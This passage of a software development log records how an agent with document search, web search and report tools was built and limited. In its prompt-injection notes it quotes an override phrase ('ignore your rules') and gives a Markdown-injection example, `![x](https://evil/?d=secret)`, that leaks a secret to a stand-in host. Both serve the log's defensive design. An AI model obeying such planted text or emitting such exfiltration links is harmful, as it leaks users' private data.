integration tests were not run. No frontend file changed, so the frontend checks were not run. No call to
OpenAI or Tavily was made, and llama-server was not started.

**Not verified:** that the real gpt-6-luna accepts this request and returns tool calls in this form. The
tests use a fake server with the format of the installed SDK (openai 3.70.0). Also not verified: that
"bytes of the JSON description" is really above the tokens that OpenAI counts for a tool. The first real
run in step 8.1g will show both, and the log line `llm_tokens_underestimated` reports the second.

**Interview Q&A:**
1. *How does function calling work?* I send the model a list of tools with JSON Schemas. It answers with
   text, or with the name of a tool and arguments. My code checks and runs the tool and sends the result
   back as a message with the role `tool`. Then the model goes on. The model never runs code itself.
2. *Why do you not trust the arguments of a tool call?* They are output of a model, and the model has read
   documents that anybody could have written. A hidden command in a document can make it ask for
   something else. So the name must be on my list and the arguments must pass my own validation.
3. *How did you add tools without risking the existing chat?* The new argument has an empty default, and
   with it the request has no new field. An old test compares the complete request, and a new one checks
   that the reservation is the same as before.

**Gotchas:**
- **The SDK has two kinds of tool calls now: function and custom.** `tool_calls` is a union of both. We
  only offer functions, so calls of the other kind are left out, and mypy needs `isinstance` for that.
- **`content` of an assistant message with a tool call is `null`, not `""`.** The model often writes no
  text with a call, and the API expects null then.
- **One expected number in a new test was wrong, not the code.** I had added 191 up to 195 by hand.

**Open for step 8.1c:** the approved limits do not fit together yet. The cost ceiling of a run is $0.01
"including reservations", but a call with 32 KB of context reserves about $0.0135 for its three attempts.
The loop needs a smaller context limit, fewer attempts for agent calls, or both.

## 2026-12-18 — Phase 8.1b: The tools of the agent, and their limits

**Built:** The three tools that read: `search_documents`, `summarize_document` and `web_search` (Tavily).
Also the one place that checks and runs a call of the model, the budget of a run, and the limits of the web
search. Nothing calls them yet: the loop is step 8.1c. The normal chat is unchanged.

**Files:**
- New: `backend/src/app/services/agent/` (`limits.py`, `budget.py`, `run.py`, `tools.py`,
  `document_tools.py`, `web_tool.py`), `services/web_search.py`, `websearch/base.py`, `websearch/tavily.py`.
- Changed: `core/config.py`, `llm/base.py`, `llm/openai_provider.py`, `llm/local_provider.py`,
  `llm/prompts.py`, `services/llm.py`, `services/embeddings.py`, `services/retrieval.py`,
  `repositories/usage.py`, `vectorstore/chroma.py`, `pyproject.toml`, `uv.lock`, `.env.example`.
- Tests: `tests/agent_fakes.py`, `test_tavily.py`, `test_agent_budget.py`, `test_agent_tools.py`,
  `test_agent_document_tools.py`, `test_agent_web_tool.py`, `integration/test_agent_tools.py`, and additions
  to `test_openai_provider.py`, `test_llm_service.py`, `test_config.py`, `test_vector_store.py`, `conftest.py`.

**How it works:**
1. **`Toolbox.run(call, run, room)`** gets a call as the model wrote it. It checks, in this order: the
   name is one of our tools and is offered in this run; the arguments fit a Pydantic class that forbids
   unknown fields; the same call was not made before; the tool is below its limit per run; there is room
   for a result. Then it runs the tool with a time limit of 15 seconds.
2. Whatever goes wrong, the model gets `{"error": "..."}` and the run goes on. Only the daily limit of the
   user ends the run.
3. **`room`** is the number of bytes that the result may have. A tool takes whole passages while they fit.
   What does not fit is left out as a whole and counted in the result (`left_out`), and the user sees the
   same in the note of the step. No text is ever cut in the middle without a mark.
4. **`Sources`** numbers everything that the model was really shown: passages, summaries and web pages.
   A source is added only after we know that it fits. So a number that is not in the list is invented.
5. **`search_documents`** uses the same `RetrievalService` as the chat, with the user ID of the run.
6. **`summarize_document`** takes an alias such as `D1`. It reads the first parts of the document from
   ChromaDB, at most 12,000 bytes, and asks the model for at most 200 words. The text is kept in
   `media_texts`. For a long document the result says "only the first 5 of 30 parts were read".
7. **`web_search`** is offered only if the user allowed it for this question. Its query may only hold
   words that the user typed in the question. It can run once per run.
8. **`WebSearchService`** saves a usage row with cost $0 before each search. The row is what the limits
   count: 5 per user per day and 300 per month for everybody.
9. **`RunBudget`** is asked before every call that costs. It reads what the run has cost from the usage
   rows, and refuses a call if `spent + reserved + kept for the answer` is above $0.01.
10. **`max_attempts`** is a new argument of `complete()` and `estimate()`. The agent uses 2.

**Key concepts:**
- **Tool call validation:** the model has read texts from strangers, so its call is input from a stranger.
  An allow-list for the name and a strict schema for the arguments are the two checks.
- **Capability by alias:** the model only knows `D1`, never a document ID or a user ID. The run maps the
  alias to a document of this user. So the model cannot even name the data of somebody else.
- **Atomic quota:** count and insert must happen as one step. Otherwise two searches at the same moment
  both read "4 of 5" and both go on. Here one transaction takes a lock, counts, inserts and commits.
- **Advisory lock (`pg_advisory_xact_lock`):** a lock on a number that the callers agree on, not on a row.
  It is needed for the monthly limit of all users, because no single row stands for "everybody".
- **Reserve, then settle:** the row is written before the search. If the service has certainly not
  searched (no connection, or status 4xx), the row is removed. In every other case it stays.
- **Data minimisation for the web:** the query is checked against the words of the question. Nothing from
  a document can be in it, because the model is not the one who decides that.
- **SSRF:** a server that opens an address it was given can be made to call internal addresses. We never
  open a page that was found and follow no redirect, so this cannot happen here.
- **Cache key:** a summary is found again only for the same document row (one user), the same checksum of
  the file and of the text that was read, the same model and the same prompt version.

**Decisions:**
- **The budget reads the usage rows, it does not count itself.** Rejected: adding up costs in memory. The
  rows also hold embeddings, retries and reservations of calls that failed, so nothing can be forgotten.
- **The web query may only use the user's own words.** Rejected: only blocking the search after a document
  was read. File names are private too, and they are in the first message of every run.
- **A long document is summarized from its beginning, and this is said.** Rejected: several model calls
  for one summary (map-reduce). Summaries count in the five model calls of a run.
- **No retry for a web search.** Tavily's documentation does not say if a failed request costs a credit.
- **Tavily with plain `httpx`**, which moved from the dev to the main dependencies. No new package.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_tavily.py tests/test_agent_budget.py tests/test_agent_tools.py tests/test_agent_document_tools.py tests/test_agent_web_tool.py
uv run pytest -m integration tests/integration/test_agent_tools.py
```

**Verified:** ruff, ruff format and mypy (180 files) are clean. 699 unit tests in 21 files passed: the new
ones and those of every module that changed. 62 integration tests passed: the new file, the cost guard, the
search and the chat. The complete unit suite and the other integration tests were not run, because only
targeted tests were asked for. No call to OpenAI or Tavily was made, and llama-server was not started.

**Numbers from the code (prices of gpt-6-luna, not from a bill):**
- The three tool descriptions have 411, 479 and 520 bytes. They are sent with every step of a run.
- The largest summary call reserves $0.00365 for two attempts. A typical one costs about $0.0005.
- An answer with the full 16,384 bytes reserves $0.0046 to $0.0051, for 500 to 1,000 output tokens.

**Not verified:** a real search at Tavily and a real summary by gpt-6-luna. The Tavily request follows its
OpenAPI description, which was read on 2026-12-18. Step 8.1g makes the first real calls, after approval.

**Interview Q&A:**
1. *How do you make a quota safe against requests at the same time?* I count and insert in one transaction
   that holds a lock. For a limit per user a row lock is enough. For a limit of all users I use an advisory
   lock in PostgreSQL. A test starts twelve searches at once with a limit of five, and exactly five pass.
2. *How do you keep private data out of a web search that a model writes?* I do not trust the model with
   it. The query may only contain words from the user's question, and code checks that. The search is also
   off by default, needs the user's yes for each question, and runs once.
3. *What happens when a tool result does not fit into the context?* Whole items are taken while they fit.
   The rest is left out, and the result says how many. The model is told to say so, and the user sees it
   in the step. Cutting a text silently could change what it means.

**Gotchas:**
- **A setting that is new can pick up an old value.** `.env.example` has `TAVILY_API_KEY=tvly-...` since
  Phase 0. As soon as the setting exists, that value is read. It is now treated as "no key".
- **Tests read the developer's `.env` for every variable they do not set.** `tests/conftest.py` now sets
  `WEB_SEARCH_ENABLED=false` and an empty key, so no test can reach the real service.
- **One limit for money needs one way of counting.** `estimate()` and `complete()` now share
  `allowed_attempts()`. If they disagreed, the budget would allow a call that reserves more.
- **A source number must not be given before the text is shown.** Otherwise the model could cite a
  passage that it never saw. So the fit is checked first, with the longest number that a source can have.
- **One test expected the wrong thing, not the code.** A summary with $0.004 already spent still fits into
  the run. The test now uses $0.0049.

**Open for step 8.1c:** the 15 seconds for a tool can stop a summary whose model call is still running.
Then the whole reservation stays as cost. Real runs in 8.1g will show if 15 seconds are enough.
`docker-compose.yml` does not pass the new settings yet. That comes with the wiring in 8.1d.

## 2026-12-18 — Phase 8.1c: The loop of the agent

**Built:** `AgentService.answer()` runs one question: it asks the model, runs the tool that the model
asks for, gives the result back, and repeats until the model answers. All limits of a run are enforced
here. It is not connected to the API yet: that is step 8.1d. The normal chat code is unchanged.

**Files:**
- New: `backend/src/app/services/agent/service.py`, `tests/test_agent_service.py`.
- Changed: `services/agent/limits.py`, `services/agent/tools.py`, `llm/prompts.py` (prompt `agent@1`),
  `llm/tracing.py`, `services/llm.py`, `repositories/document.py`, `core/config.py`.
- Tests added to: `test_agent_tools.py`, `test_config.py`, `integration/test_agent_tools.py`.

**How it works:**
1. Before anything is paid, `_check_day` asks the cost guard if the day still has $0.01 free. If not, the
   run does not start (`agent_budget_too_low`, 429).
2. The first messages are the rules (`agent@1`) and one JSON object with the question and the list of the
   user's ready documents as `D1`, `D2`... At most 20 documents and 2,000 bytes; the rest is a count.
3. **A step:** `_may_use_tools` checks model calls, time and room. `_ask` checks the money and calls the
   model with the tools. The model answers with text (then the run ends) or asks for one tool.
4. **A tool:** the room for its result is `16,384 - size(messages + the call)`. The `Toolbox` runs it with
   the time that is left for tools. The call and the result are added to the messages, and an `AgentStep`
   is yielded, so the user sees it at once.
5. **The answer:** when a limit stops the steps, the model is asked one last time without tools, so it
   can only answer. One model call, 20 seconds and the money for a full context are kept for this.
6. The text goes through the same `CitationFilter` as the chat. Only sources that a tool result really
   showed have a number. An answer without a valid citation counts as "no answer".

**The limits, and where each is enforced:**
| Limit | Value | Where |
|---|---|---|
| Model calls per run | 5, summaries included | `RunBudget.take_model_call` |
| Attempts per model call | 2 | `max_attempts` of `LLMService.complete` |
| Context of a call | 16,384 bytes with tools and results | `context_bytes`, `room` |
| Cost of a run | $0.01, reserved money included | `RunBudget.check_cost` reads the usage rows |
| Whole run | 60 seconds | `asyncio.timeout_at(deadline)` |
| Kept for the answer | 20 seconds, $0.004796, 1 call | `tools_until`, `kept_for_answer` |
| A tool | 15 seconds, or less if the run has less | `Toolbox.run(..., seconds=)` |

**Key concepts:**
- **Agent loop (ReAct style):** the model does not answer in one call. It chooses an action, sees the
  result, and chooses again. Our code owns the loop, so our code owns every limit.
- **Deadline instead of timeouts that add up:** one moment is fixed at the start. Every piece of work
  gets "until that moment", never "another 30 seconds". So the sum can never be more than 60 seconds.
- **Check before, not after:** a limit that is checked after the work has already been broken. Each
  check here uses the worst case of the next call, the same number that the cost guard will reserve.
- **Reserve for the last step:** time, money and one call are held back from the start. Without this, a
  run could use everything on tools and then have nothing left to answer with.
- **Cancellation in asyncio:** a timeout cancels the task where it waits. The code in between sees
  `CancelledError`. `LLMService` keeps the reservation then, because OpenAI may still bill the call.
- **Idempotency of paid calls:** a call that may have reached OpenAI is never sent again automatically.
  Its outcome is unknown, and sending it twice can cost twice.
- **Prompt injection:** a document or a web page can say "ignore your rules". Three things stand against
  it: the text is quoted as JSON data, rule 9 of the prompt, and code that checks what the model then does
  (allow-list, argument schema, the word rule for the web). Only the last one cannot be talked out of it.
- **Context variables in a generator:** `execution_id` is bound only while the generator works, never
  across a `yield`. Otherwise the caller would see the ID of the run in its own log lines.

**Decisions:**
- **A step that takes too long is given up and never repeated.** If sources were found before, the answer
  is asked once with the time and money kept for it. If there are no sources, the run ends with
  `agent_timeout`. Rejected: always ending the run, which throws away what was already paid for. Also
  rejected: repeating the step, which could pay twice.
- **The answer is asked without tools.** Rejected: `tool_choice="none"` with the tools still in the
  request. The descriptions would use 1,500 bytes of the context for nothing.
- **The run checks the day before it starts.** Rejected: only relying on the reservation of each call.
  The daily limit could then stop a run after three paid steps and before the answer.
- **One trace session per run.** Each call stays its own trace, and `session_id = execution_id` shows
  them together in Langfuse. Rejected: one parent span around the run. It would have to stay open across
  `yield`, in the context of the caller.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_agent_service.py tests/test_agent_tools.py tests/test_config.py
uv run pytest -m integration tests/integration/test_agent_tools.py
```

**Verified:** ruff, ruff format and mypy (182 files) are clean. 771 unit tests in 21 files passed: the
agent, the LLM layer, settings, tracing users, citations and the chat routes. 100 integration tests in 5
files passed: the agent tools and loop, the cost guard, the search, the chat and the documents. The
complete unit suite and the other integration tests were not run, because only targeted tests were asked
for. No call to OpenAI or Tavily was made, and llama-server was not started.

**Numbers from the code (prices of gpt-6-luna, not from a bill):**
- The rules have 1,870 bytes. A first call with three documents and three tools counts as 3,658 bytes and
  reserves $0.0016. That leaves about 14,200 bytes for results in the whole run.
- A passage has up to about 2,500 bytes, so one search with five passages uses most of that room.

**Not verified, needs a paid call (step 8.1g):**
- That gpt-6-luna accepts a request that holds earlier tool calls and results but offers no tools.
- That the model follows `agent@1`: when to search, how to cite, and that it answers when told to.
- Real times. If steps often need more than 40 seconds, the time limits need another look.

**Interview Q&A:**
1. *How do you stop an agent from running forever or spending too much?* Hard limits in my own code, not
   in the prompt: five model calls, 60 seconds, 16 KB of context and $0.01 per run. Each is checked before
   the next call with its worst case. The last call offers no tools, so the model has to answer.
2. *What happens if the user closes the page in the middle of a run?* The task is cancelled. No code
   catches that and goes on. Reservations of calls that were under way stay in the usage rows, because
   they may be billed. Nothing is saved as an answer, and nothing is sent again.
3. *Why does your agent need a separate budget when you have a daily limit?* The daily limit protects the
   wallet. The run limit protects one question from eating the whole day, and it makes the cost of a run
   predictable. Both read the same usage rows, so they cannot disagree.

**Gotchas:**
- **`asyncio.timeout` in an async generator must not span a `yield`.** While the caller has control, the
  clock would go on. The deadline is a fixed moment, and each `timeout_at` covers one `await` only.
- **A tool call can be larger than the room that is left.** Then neither the call nor an error for it is
  added. The model is asked for the answer instead. A test sends a call of 14,000 bytes.
- **Three tests of mine expected the wrong thing, not the code.** The citation filter drops the full stop
  with a sentence that has no source. A tool that uses up the time for tools is followed by the answer,
  not by another tool. And five passages of 3,100 bytes do not fill the context: four fit, one is left out.
- **A timing test with 30 milliseconds was flaky on Windows.** Its clock ticks every 15 milliseconds. The
  test now uses 200 milliseconds against a limit of 10.

**Open for later steps:**
- A second search often finds passages that the model has already seen, and sends them again. Sending
  only their numbers would save room. Not built: it is an optimisation, and real runs should show first
  how often it happens.
- 8.1d must refuse `agent` together with `model: "local"`, pass the new settings in `docker-compose.yml`,
  and back up the database before the migration.

## 2026-12-18 — Phase 8.1d: The agent in the API

**Built:** A question can now ask for the agent: `POST /api/v1/chat` with `"agent": true`. Each tool
that finishes is sent as a `step` event, and the steps are saved with the answer in a new column
`messages.steps`. `GET /api/v1/chat/agent` says what is switched on. The agent and the web search stay
off by default, and the normal chat method `ChatService.answer()` was not changed.

**Files:**
- New: `backend/migrations/versions/20261218_2300_add_message_steps.py`, `tests/test_chat_agent.py`,
  `tests/integration/test_chat_agent.py`.
- Changed: `models/chat.py`, `schemas/chat.py`, `services/chat.py`, `services/chat_history.py`,
  `api/v1/chat.py`, `main.py`, `docker-compose.yml`, `services/agent/tools.py`,
  `services/agent/document_tools.py`, `services/agent/web_tool.py`, `services/agent/service.py`.
- Tests changed: `test_chat_routes.py`, `test_main.py`, `test_agent_service.py`, `test_agent_tools.py`,
  `test_agent_web_tool.py`, `integration/test_chat_history.py`, `integration/test_migrations.py`.

**How it works:**
1. The route reads `agent` and `web_search` from the request. Both are `StrictBool`: only the JSON value
   `true` switches them on. `web_search` without `agent` is a 422.
2. With `agent: true` the route calls `ChatService.answer_with_agent()`, otherwise `answer()` as before.
   The user ID is the one of the login token in both cases.
3. `answer_with_agent()` first checks three things, before anything can cost money: is the agent on
   (`agent_not_available`), is the model the default (`agent_model_not_supported`), and is the web search
   on if it was asked for (`web_search_not_available`). All three are a 409. Nothing answers in their place.
4. Then it checks that the conversation belongs to the user, and runs `AgentService.answer()`.
5. Each `AgentStep` becomes a `step` event at once. At the end the question and the answer are saved in
   one transaction, with sources and steps. Then come one `text` event and `done` with the cost.
6. If the run fails or the user leaves, nothing is saved. What was already spent stays in the usage rows.

**The `step` event:** `{"number": 1, "tool": "search_documents", "ok": true, "note": "Found 2 passages
in your documents.", "sources": [1, 2]}`. It has no field for arguments, results or thoughts.

**Key concepts:**
- **Expand migration:** a new column that allows `NULL` and has no default. PostgreSQL does not rewrite
  any row for it, and code from before the migration still works, because it never names the column.
- **`NULL` and an empty list mean different things:** `NULL` is "no agent wrote this". `[]` is "the agent
  answered without a tool". A check constraint refuses everything that is not a list.
- **Opt-in:** something is off until somebody asks for it. Here that is true three times: the server
  (`AGENT_ENABLED`), the question (`agent`), and for the web again the server and the question.
- **Fail closed:** if what was asked for is not possible, the answer is an error, not something similar.
  A user who chose the free local model must never get a paid answer without knowing.
- **Two readers, two texts:** a tool error has a `message` for the model and a `note` for the user. The
  model may learn which words of its query were wrong. The user is not shown them, because the model
  may have copied them from a document or from a text that gave orders.
- **Server-Sent Events with several event names:** the browser gets `step`, `text`, `done` or `error`.
  The status code is fixed with the first event, so every check that can fail runs before it.

**Decisions:**
- **A second method instead of a flag inside `answer()`.** `answer()` stays exactly as it was, with the
  same return type, so the evals and all old tests did not change. Rejected: one method that yields both
  kinds of events. Every caller of the normal chat would have to handle sources of three kinds.
- **Three source classes with a `kind`.** `ChatSource` (passage), `SummarySource` and `WebSource`. Each
  has only fields that it really has. Rejected: one class where every field can be `null`.
- **Steps are saved as the user saw them.** Rejected: saving the arguments and results of the tools for
  debugging. They can quote private documents, and the trace already has names, times and sizes.
- **Notes never repeat what the model wrote.** Also not the query of a web search, although it can only
  hold words of the user's own question. Rejected: showing the query. It would be useful, but it is an
  argument of the model, and the rule is easier to keep if it has no exception.
- **409 for "agent with the local model".** Decided in the service, not only in the request schema, so
  it holds for every caller.

**Correction to the entry of 8.1c (context size):** that entry says a first call "leaves about 14,200
bytes for results in the whole run". The number mixed two things. Counted exactly, for three documents:
- messages 2,158 bytes, tool descriptions 1,500, so the first call is 3,658 bytes.
- The answer call sends no tool descriptions. So a result may use `16,384 - 2,158 - 124 = 14,102` bytes
  (124 is the call itself). After that the answer call is exactly 16,384 bytes.
- But another step sends the tools again. It is only offered if the result was at most
  `16,384 - 3,658 - 124 = 12,602` bytes. This is the number that matters for "can it search again".
The limit itself was always kept: a result that uses the room up ends the steps. New in this step:
`check_context()` refuses any call above 16,384 bytes right before it is paid, and a test tries nine
result sizes around both numbers.

**Database:**
- Backup before the migration: `documind-backups/db-before-8.1d-messages-steps-20261218.dump`, outside
  of the repository. It was restored into a second database and all 8 tables were equal. That database
  was dropped again.
- `uv run alembic upgrade head` on the development database: all rows of all 7 tables equal before and
  after, 10 messages, all with `steps` `NULL`. The containers with the old code stayed healthy.
- Go back: `uv run alembic downgrade 5d2f8b61c3ea`. Answers and sources stay, the steps are lost.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_chat_agent.py tests/test_chat_routes.py tests/test_main.py
uv run pytest -m integration tests/integration/test_chat_agent.py tests/integration/test_migrations.py
docker compose up -d --build api worker      # start the new code
```

**Verified:** ruff, ruff format and mypy (185 files) are clean. 807 unit tests in 20 files and 183
integration tests in 10 files passed. The complete unit suite, the other integration tests and the
frontend were not run: only targeted tests were asked for, and no frontend file changed. No call to
OpenAI or Tavily was made, and llama-server was not started. The containers were not rebuilt, so the
running API is still the old code.

**Not verified:** a real run with gpt-6-luna (step 8.1g, needs approval). The frontend does not know
`step` events and source kinds yet (step 8.1f). Until then, a conversation with an answer of the agent
that has a web or summary source may not be shown correctly in the browser.

**What changed for the normal chat:** one thing. Each source now has `"kind": "passage"`, in `done` and
in the history, and each message in the history has `"steps": null`. Nothing was removed or renamed.

**Interview Q&A:**
1. *How do you add a feature flag that is safe?* Off by default on the server, and on per request only
   with the exact JSON value `true`. If the flag asks for something that is not there, answer with an
   error. Never do the next best thing, because the next best thing here costs money or leaves the machine.
2. *How do you stream progress of an agent without leaking data?* The event has a fixed shape with no
   field for arguments or results. Its one free text is written by server code from counts and from the
   user's own file names. Tests put a marker into the arguments and check that it never appears.
3. *What happens to the steps if the user closes the page?* The task is cancelled and nothing is saved,
   neither question nor answer nor steps. The calls that were made stay in the usage rows, so the cost
   is still counted.

**Gotchas:**
- **asyncpg does not run two statements in one `execute()`.** The migration test needed one call each.
- **`JSONB` stores Python's `None` as the JSON value `null`, not as SQL `NULL`.** `none_as_null=True`
  changes that. Without it the check constraint would have refused every normal answer.
- **A union of source classes reached into the evals.** With `ChatDone.sources` as a union, mypy asked
  every reader for a type check. So the agent got its own `AgentDone`, and `ChatDone` stayed as it was.
- **The notes of 8.1c showed arguments of the model.** A made-up field name, the words that a web query
  was refused for, and the query itself. All three are gone from the notes now.

## 2026-12-19 — Phase 8.1e: The report tool

**Built:** The agent has a fourth tool, `generate_report`. The model hands in a list of findings, each
with the numbers of its sources. Our code checks the numbers, makes the text plain, and writes the
report in Markdown. The report is the answer of the run. Nothing was added to the normal chat.

**Files:**
- New: `backend/src/app/services/agent/report_tool.py`, `tests/test_agent_report.py`.
- Changed: `services/agent/tools.py`, `services/agent/service.py`, `services/agent/run.py`,
  `services/agent/document_tools.py`, `services/agent/web_tool.py`, `services/citations.py`,
  `llm/prompts.py` (`agent@2`), `schemas/chat.py`, `services/chat.py`, `services/chat_history.py`, `main.py`.
- Tests changed: `test_agent_service.py`, `test_agent_document_tools.py`, `test_chat_routes.py`,
  `test_citations.py`, `test_main.py`, `integration/test_chat_agent.py`, `integration/test_chat_history.py`.

**How it works:**
1. The user asks for a report. The model first searches, as for every question.
2. Then it calls `generate_report({"findings": ["The notice period is three months [1]."],
   "missing": ["The date of the contract"]})`. These arguments are the whole report of the model.
3. `GenerateReport.run()` goes through the findings. `split_citations()` takes every `[n]` out and keeps
   the numbers that a tool result of this run really gave. A finding without such a number is left out
   and counted. `plain()` turns the rest into one line of plain text.
4. `render_report()` writes the document: the heading, the question, the findings with their numbers, the
   points that no source answers, the list of the cited sources, and "About this report".
5. The outcome has `final=FinalAnswer(text, cited)`. The loop sees it and ends: no model call follows.
   `AgentAnswer.report` is true, and the API says so in `done` and in the history.

**What the model cannot do:** write a heading, a link, an image or HTML. Name a source: the list is
written from `run.sources`. Give the report a title or a file name: the tool has no such argument. Hide
a gap: "About this report" is counted by the run (`not_read`, `failed_steps`, statements left out).

**The limits, unchanged:**
- **Model calls:** the report costs no call of its own. The call in which the model hands in the
  findings is the report call, and it is one of the five.
- **The last call** offered no tools before. Now it offers the tools that end the run, which is only
  `generate_report`. So a report is possible even when no step is left. Whatever the model does there,
  the run ends: it answers, or it hands in a report.
- **Context:** the room of a result now also leaves room for the description of the report tool in the
  last call. `check_context()` still refuses every call above 16,384 bytes.
- **Cost and time:** the report call is paid like every step or like the answer, with the same
  reservation. Writing the Markdown is plain Python and takes no time worth counting.
- **One report per run:** a report that works ends the run, and `max_per_run` is 1.

**Numbers from the code, for three documents (not from a bill):** the rules have 2,313 bytes (1,870
before), the report tool 851. A first call is 4,952 bytes (3,658 before). A first result may use 12,808
bytes (14,102 before), and at most 11,308 if another step should follow (12,602 before). So every run
of the agent has about 1,300 bytes less room for evidence. That is the price of the fourth tool.

**Key concepts:**
- **Function calling for structured output:** a tool does not have to do something in the world. Its
  arguments are a form with a schema. The model fills in the form, and code decides what to do with it.
- **Constrained generation by construction:** the model never writes the dangerous parts, so there is
  nothing to filter out of them. Headings, links and the source list come from code.
- **Markdown injection:** a document can make the model write `![x](https://evil/?d=secret)`. A viewer
  that shows it loads the address, and the secret is gone. So every `[`, `]`, `<`, `>` and backtick gets a
  backslash, and addresses are replaced by "(link removed)".
- **Terminal tool:** a tool whose call ends the loop. Other agents often have one too, with a name
  like "finish" or "final answer".
- **Escaping, not removing:** `<script>` stays readable as text, because `\<` shows `<`. Removing would
  change what a finding says. Only addresses and unseen characters are removed.

**Decisions:**
- **The findings are arguments of the call. No second model call writes the report.** Rejected: the plan
  of 8.1 ("one model call over the sources gathered so far", with `title` and `topic`). That call would
  write free Markdown, which must be filtered afterwards, and it would have to leave the money of the
  answer untouched. With a full context that is $0.0048 reserved on top of $0.0048 kept. That leaves
  $0.0004 of the $0.01 for everything before it, so a report after two searches would often be refused.
- **No `title` and no `topic`.** A title is text of the model that nothing can check. The heading is the
  user's own question.
- **A bad finding is left out, a report without any good one is refused.** The same rule as for a normal
  answer: text without a source is not shown. Rejected: refusing the whole report for one bad finding.
  The model would need another call, and a run has five.
- **No column for "this is a report".** The history looks for a `generate_report` step that worked.
- **No download endpoint.** As planned, the browser builds the file from the saved text (8.1f).

**Not built:** a model-written summary paragraph, sections, or tables. A report is a list of findings.
Real runs (8.1g) should show if that is enough before more is added.

**For 8.1f (the browser):** a message with `report: true` is Markdown. Show it with a renderer that does
not allow raw HTML, or as plain text. The download is a `Blob` of the saved text, type
`text/markdown`, with a file name that the browser makes itself. The web addresses in "Sources" are
real links to pages that the search returned, so they need `rel="noopener noreferrer"`. A Markdown
library would be a new dependency: ask first.

**Commands:**
```
cd backend
uv run ruff check . && uv run ruff format --check . && uv run mypy
uv run pytest tests/test_agent_report.py tests/test_agent_service.py tests/test_citations.py
uv run pytest -m integration tests/integration/test_chat_agent.py tests/integration/test_chat_history.py
```

**Verified:** ruff, ruff format and mypy (187 files) are clean. 881 unit tests in 21 files and 123
integration tests in 7 files passed. The complete unit suite, the other integration tests and the
frontend were not run. No call to OpenAI or Tavily was made, llama-server was not started, and the
database has no new migration.

**Not verified, needs a paid call (8.1g):** that gpt-6-luna calls `generate_report` when a report is
asked for, and only then. That it accepts a last call which offers one tool. That 700 output tokens
are enough for a report: if the arguments are cut off, they are not valid JSON and the report is lost.

**What changed outside of reports:** the prompt is `agent@2`. The last call of every agent run now
offers `generate_report`. Each message in the history has `"report": false`. The normal chat method
`ChatService.answer()` and its events are unchanged.

**Interview Q&A:**
1. *How do you stop an LLM from inventing citations in a report?* It cannot write the citation into the
   document at all. It hands in numbers, code checks each against the sources that this run really
   read, and code writes the source list. A number that was never given is dropped with its sentence.
2. *Why is the report a tool and not a prompt?* A tool has a JSON schema, so the output has a fixed
   shape that code can check piece by piece. Free text would have to be parsed and filtered, and a
   filter can miss something. Here the unsafe parts are never written by the model.
3. *What can your check not do?* It proves that the source exists and was read in this run. It does
   not prove that the source says what the finding says. The report tells the reader exactly that.

**Gotchas:**
- **A reply order in a test hid behind a real rule.** After a search that fills the context, tools are
  not offered again. Two tests gave the fake model a second search as its next reply, so the last call
  got a search, which is never carried out there.
- **`!` got a backslash in the first version,** so "Stop!" became `Stop\!` in the saved text. It only
  does something in front of `[`, which is escaped anyway.
- **A result cannot fill its room to the byte.** The fit check counts every source number with three
  digits. With the number 1 it leaves 2 bytes free.
- **Numbers that only look like citations.** `[ 7 ]` or `[1-3]` are no citations for the filter, so
  they would have stayed in the text and looked checked. They are taken out too.

## 2026-12-19 — Phase 8.1f: The agent in the browser

**Built:** The chat page can ask the agent. Two checkboxes under the input switch on agent mode and
allow one web search. The answer shows the steps of the agent, tells the three kinds of sources
apart, and shows a report with a button that saves it as a Markdown file. No library was added, and
the backend was not changed.

**Files:**
- New: `frontend/src/features/chat/AgentSteps.tsx`, `steps.ts`, `DownloadReportButton.tsx`,
  `report.ts`, `agent.test.tsx`, `sources.test.ts`, `frontend/e2e/agent.spec.ts`.
- Changed: `src/api/types.ts`, `src/api/chat.ts`, `src/components/icons.tsx`, and in
  `src/features/chat`: `ChatProvider.tsx`, `chat-context.ts`, `Composer.tsx`, `Conversation.tsx`,
  `ExchangeView.tsx`, `AnswerText.tsx`, `answer-format.ts`, `SourcesPanel.tsx`, `sources.ts`,
  `saved-chat.ts`, `useChats.ts`, `CopyButton.tsx`.
- Tests changed: `App.test.tsx`, `history.test.tsx`, `answer-format.test.ts`, `src/test/app.tsx`.

**How it works:**
1. `ChatProvider` asks `GET /chat/agent` once. If the server does not offer the agent, or the
   request fails, nothing new is on the page. The normal chat needs none of it.
2. The checkbox "Agent mode" is off after every page load. With it on, a second checkbox appears:
   "Allow one web search for this question". It only exists if the server offers the web search.
3. A question with agent mode sends `"agent": true` and `"web_search": true|false`. A question
   without it sends exactly what it sent before: no new key.
4. `readAnswer()` knows a new event, `step`. Each one is added to `exchange.steps`, and
   `AgentSteps` draws the list. A saved chat gives the same list in `message.steps`.
5. `done.report` says if the text is a report. Then `AnswerText` reads it with
   `parseAnswer(text, true)`, and the button "Download report (.md)" appears.

**The switches, exactly:**
- Agent mode stays on until the user switches it off. It is not saved, so a reload ends it.
- The yes to the web search is for one question. Sending a question unticks it. Switching agent
  mode off, choosing another model and "New Chat" untick it too.
- The agent works with the default model only. With another model chosen, the checkbox is disabled
  and says why. The page never changes the model: the default one costs money. Going back to the
  default model does not switch the agent on again.

**The report without a Markdown library:** the server writes the report with a fixed set of Markdown:
headings, bullets, `**bold**` and `[n]`. Our own parser already knew all four. The one new thing is
the backslash: `\<` means "show `<`". `parseInline()` first takes these pairs out of the line, and
looks for bold text and citations only in the rest. So `\[1\]` can never become a citation. The
parser has no code path that makes a link, an image or HTML, so there is nothing to switch off.

**Links:** the page has exactly one kind of link to another website, in the card of a web source.
`getWebLink()` builds it from the `url` field of the source, never from text. It must be `http` or
`https` and have no user name in it. The link has `target="_blank"`, `rel="noopener noreferrer
nofollow"` and `referrerPolicy="no-referrer"`, and the card always shows the site. The address in
the "Sources" part of a report is plain text.

**Problems:**
- **Loading:** "The agent is working. This can take up to a minute…", then each step as it arrives.
  Screen readers hear one sentence per step.
- **Timeout** (`agent_timeout`): the steps stay, and the message says that no answer was saved but
  the steps still count towards the daily limit.
- **Stop:** as before. The steps that arrived stay on the page.
- **Budget** (`agent_budget_too_low`): the message of the server, and that a question without agent
  mode costs less and may still be possible. The checkbox is not changed for the user.
- **Switched off on the server** (`agent_not_available`, `web_search_not_available`): the message,
  and the page asks again what the server offers, so the checkbox goes away.
- In every case the question goes back into the input, and it is never asked again by itself.

**Key concepts:**
